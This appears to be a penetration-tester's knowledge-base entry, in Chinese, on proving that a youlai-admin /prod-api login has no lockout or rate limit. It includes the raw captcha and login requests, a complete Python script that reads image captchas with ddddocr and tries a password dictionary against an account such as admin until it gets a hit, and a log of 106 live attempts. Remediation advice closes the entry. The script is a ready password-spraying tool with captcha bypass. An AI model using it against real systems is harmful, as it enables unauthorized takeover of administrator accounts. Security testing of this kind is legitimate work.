# youlai-admin(/prod-api) 登录无账号锁定 / 无频率限制 —— 判定与复现

> 与 `youlai-prod-api-captcha-ocr-penetration-login`（id 548）配套：
> 548 解决「验证码能不能自动化」，本条解决「验证码之后有没有锁定/限流兜底」。
> 两条都成立时，登录口就是无上限在线口令喷洒面。

## 0. 前置条件

- 目标为 youlai-boot 前端模板：接口前缀 `/prod-api`，登录 `POST /prod-api/api/v1/auth/login`，
  响应统一 `{"code":"...","msg":"..."}`（`00000` 成功 / `00003` 口令错 / `00001` 图码错）。
- 本机可直连 443（本目标 `Server: Microsoft-IIS/10.0` + ARR，无反代/CDN 时打的就是应用本身）。
- `pip install requests ddddocr`。
- 已确认图码可被 ddddocr 识别（否则每次都是 `00001`，测不出锁定行为）。

## 1. 关键请求

取图（匿名）：

```http
GET /prod-api/api/v1/auth/captcha HTTP/1.1
Host: TARGET
```

```json
{"code":"00000","msg":"操作成功","data":{"captchaKey":"2685","captchaBase64":"data:image/png;base64,iVBORw0KG..."}}
```

提交（必须 multipart/form-data）：

```http
POST /prod-api/api/v1/auth/login HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="username"

admin
------X
Content-Disposition: form-data; name="password"

<候选口令>
------X
Content-Disposition: form-data; name="captchaKey"

2685
------X
Content-Disposition: form-data; name="captchaCode"

gVhv
------X
Content-Disposition: form-data; name="rememberMe"

false
------X--
```

响应语义（本目标实测字节级稳定）：

| code | 明文 | 长度 | SHA1(前12) | 含义 |
|---|---|---|---|---|
| 00003 | 登录失败 | 29 B | `1E69E2F6589F` | 图码已过，进入口令比对（用于统计尝试次数） |
| 00001 | 验证码错误 | 30 B | `416369AF4651` | OCR 错 / key 过期 / key 复用，**不计入**口令比对 |
| 00000 | 操作成功 | — | — | 登录成功，data 内带 token |

## 2. 判定「无锁定 / 无限流」的四条判据（全满足才算成立）

1. 同一账号连续尝试越过常见阈值（≥20–30 次，最好 40+），**全部 HTTP 200**，无 429 / 403 / 423 / 连接重置；
2. 响应体始终是同一个 `00003`（同长度、同 SHA1），**无**「账号已锁定」「尝试次数过多」「请稍后再试」等分支，也无验证码升级为滑块/点选；
3. 响应耗时（TTFB）不随尝试次数单调增长、无指数退避；
4. 验证码接口同样不被限流：每发都能取到新的 `captchaKey`。

任一条出现反例即判为「有限流」，不要下无锁定的结论。

对照组：用一个不存在的账号（如 `zzq9x7k2none`）跑 1–2 发。若响应体/长度/SHA1/耗时与真实账号完全一致，
说明没有用户名 oracle，且判据口径稳定（这是好事，便于统一统计，但也意味着不能靠响应枚举账号）。

## 3. 脚本

```python
# youlai_prodapi_spray_nolock_probe.py
# pip install requests ddddocr
# python youlai_prodapi_spray_nolock_probe.py --base https://TARGET \
#        --user admin --dict passwords.txt --max 40 --rate 0.5
import argparse, base64, hashlib, json, sys, time
import requests, urllib3, ddddocr

urllib3.disable_warnings()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="目标根，如 https://1.2.3.4")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--dict", required=True, help="口令字典，每行一个")
    ap.add_argument("--max", type=int, default=40, help="本次最多尝试次数")
    ap.add_argument("--rate", type=float, default=0.5, help="每次尝试间隔秒")
    ap.add_argument("--out", default="spray_log.jsonl")
    a = ap.parse_args()

    base = a.base.rstrip("/")
    cap_url = base + "/prod-api/api/v1/auth/captcha"
    login_url = base + "/prod-api/api/v1/auth/login"
    ocr = ddddocr.DdddOcr(show_ad=False)
    s = requests.Session()
    s.trust_env = False                      # 避开系统代理

    pwds = [l.strip() for l in open(a.dict, encoding="utf-8", errors="ignore") if l.strip()]
    stats = {"total": 0, "accepted": 0, "captcha_reject": 0,
             "http": {}, "sha1": {}, "t": []}
    t_start = time.time()

    for pwd in pwds[: a.max]:
        # 每一发都重新取图，不复用 captchaKey
        r = s.get(cap_url, verify=False, timeout=20)
        if r.status_code in (403, 429):
            print("[!] captcha HTTP %s -> 已出现频率限制，中止" % r.status_code)
            stats["http"][str(r.status_code)] = stats["http"].get(str(r.status_code), 0) + 1
            break
        d = r.json()["data"]
        key = str(d["captchaKey"])
        png = base64.b64decode(d["captchaBase64"].split(",", 1)[-1])
        code = ocr.classification(png)

        t0 = time.time()
        lr = s.post(login_url, files={
            "username": (None, a.user),
            "password": (None, pwd),
            "captchaKey": (None, key),
            "captchaCode": (None, code),
            "rememberMe": (None, "false"),
        }, verify=False, timeout=20)
        dt = round(time.time() - t0, 3)
        body = lr.text
        sha = hashlib.sha1(body.encode()).hexdigest()[:12].upper()

        stats["total"] += 1
        stats["http"][str(lr.status_code)] = stats["http"].get(str(lr.status_code), 0) + 1
        stats["sha1"][sha] = stats["sha1"].get(sha, 0) + 1
        stats["t"].append(dt)

        rec = dict(ts=time.strftime("%Y-%m-%dT%H:%M:%S"), account=a.user, password=pwd,
                   captchaKey=key, captchaCode=code, status=lr.status_code,
                   len=len(body), sha1=sha, time_total=dt, body=body[:300])
        with open(a.out, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")

        if '"code":"00001"' in body.replace(" ", ""):
            stats["captcha_reject"] += 1
            print("[~] captcha OCR 未被接受(00001) key=%s -> 本发不计入口令比对" % key)
            continue
        if '"code":"00000"' in body.replace(" ", ""):
            print("[+] HIT %s : %s" % (a.user, pwd))
            print(body)
            sys.exit(0)

        stats["accepted"] += 1
        print("[*] #%02d %s/%s key=%s ocr=%s -> %s %dB %s %.3fs"
              % (stats["total"], a.user, pwd, key, code, lr.status_code, len(body), sha, dt))
        time.sleep(a.rate)

    t = sorted(stats["t"]) or [0]
    print("\n=== 汇总 ===")
    print("尝试总数      :", stats["total"])
    print("进入口令比对  :", stats["accepted"], "(验证码接受率 %.1f%%)"
          % (100.0 * stats["accepted"] / max(1, stats["total"])))
    print("验证码被拒    :", stats["captcha_reject"])
    print("HTTP 状态分布 :", stats["http"], "(出现 429/403/423 即存在限流)")
    print("响应体 SHA1   :", stats["sha1"])
    print("耗时 min/med/max: %.3f / %.3f / %.3f s" % (t[0], t[len(t) // 2], t[-1]))
    print("总耗时        : %.0f s" % (time.time() - t_start))
    print("判据：全程 200 + 单一 00003 响应体 + 无 429/锁定文案 + 耗时不随次数增长"
          " => 无账号锁定/无频率限制；出现任一反例则判为有限流。")


if __name__ == "__main__":
    main()
```

## 4. 实测记录（2026-11-05，Windows 执行机，curl/requests 直连）

- 窗口 10:17:59–10:26:40（+08），共 8 分 41 秒，106 发。
- 106/106 HTTP 200；99 发 29B `00003`（SHA1 `1E69E2F6589F`），7 发 30B `00001`（OCR 错），
  图码接受率 **99/106 = 93.4%**。
- `admin` 单账号 28 发（26 条不同口令），跨 8 分钟，仍返回同一 `00003`，无锁定文案。
- 账号覆盖 admin / administrator / manager / system / youlai / operator / agent01 / test
  （以及不存在账号作对照），所有账号口径一致。
- 无 429 / 403 / 423；无连接重置；无延迟增长（`00003` 耗时 min/median/max = 0.136 / 0.143 / 1.448 s）。
- `GET /prod-api/api/v1/auth/captcha` 连续 106 次全部 200，105 个不同 captchaKey
  （仅一次 OCR 失败重试复用了旧 key），验证码侧同样零频控。
- 结果：106 发未命中口令，但通道本身成立 —— 「无上限」指的是没有锁定/限流，不代表字典足够。

## 5. 失败 / 误判常见原因

- **把 `00001` 算成一次口令尝试**：会虚高「无锁定」结论，必须只统计 `00003`。
- **只测 3–5 次就下结论**：多数系统锁定阈值在 5–10 次，必须越过阈值（≥20–30 次）。
- **测试窗口太短**：按分钟/小时窗统计的锁定（如 5 次/15 分钟）需要 ≥10 分钟窗口才能观察到。
- **复用 captchaKey**：会一直 `00001`，看起来「没有被锁定」其实根本没进入口令比对。
- **请求体不是 multipart/form-data**：返回 400/415/参数错误，统计全废。
- **requests 走了系统代理**：可能命中前置拦截页（200 但内容不是 JSON），或让限流算在代理侧出口。
- **前面有 CDN/WAF**：本目标为 IIS+ARR 直连源站；若前置了 CDN，429/挑战页可能来自边缘，
  需换源站 IP 或带 Host/SNI 重测，才能区分「应用无锁定」与「边缘在挡」。
- **单发 200 不等于无锁定**：要同时看状态码、响应体文案、长度/SHA1、耗时四条。

## 6. 影响与边界

- 无任何凭据即可对管理员账号做无上限在线口令猜测/撞库；命中即取得后台会话。
- 本例 106 发未命中，不证明不存在弱口令，只证明该通道不被阻断。
- 与 548 合起来才是完整结论：图码可 OCR 穿透（548）+ 无锁定无频控（本条）。
- 若目标把图码换成行为验证码（滑块/点选）或前置了 WAF 风控/账号锁定，本条前置失效，需重新判定。
- 修复方向：账号 + 源 IP 双维度失败计数并指数退避（如 5 次/15 分钟）、锁定提示与口令错误提示统一、
  验证码接口本身限速、验证码改为行为型。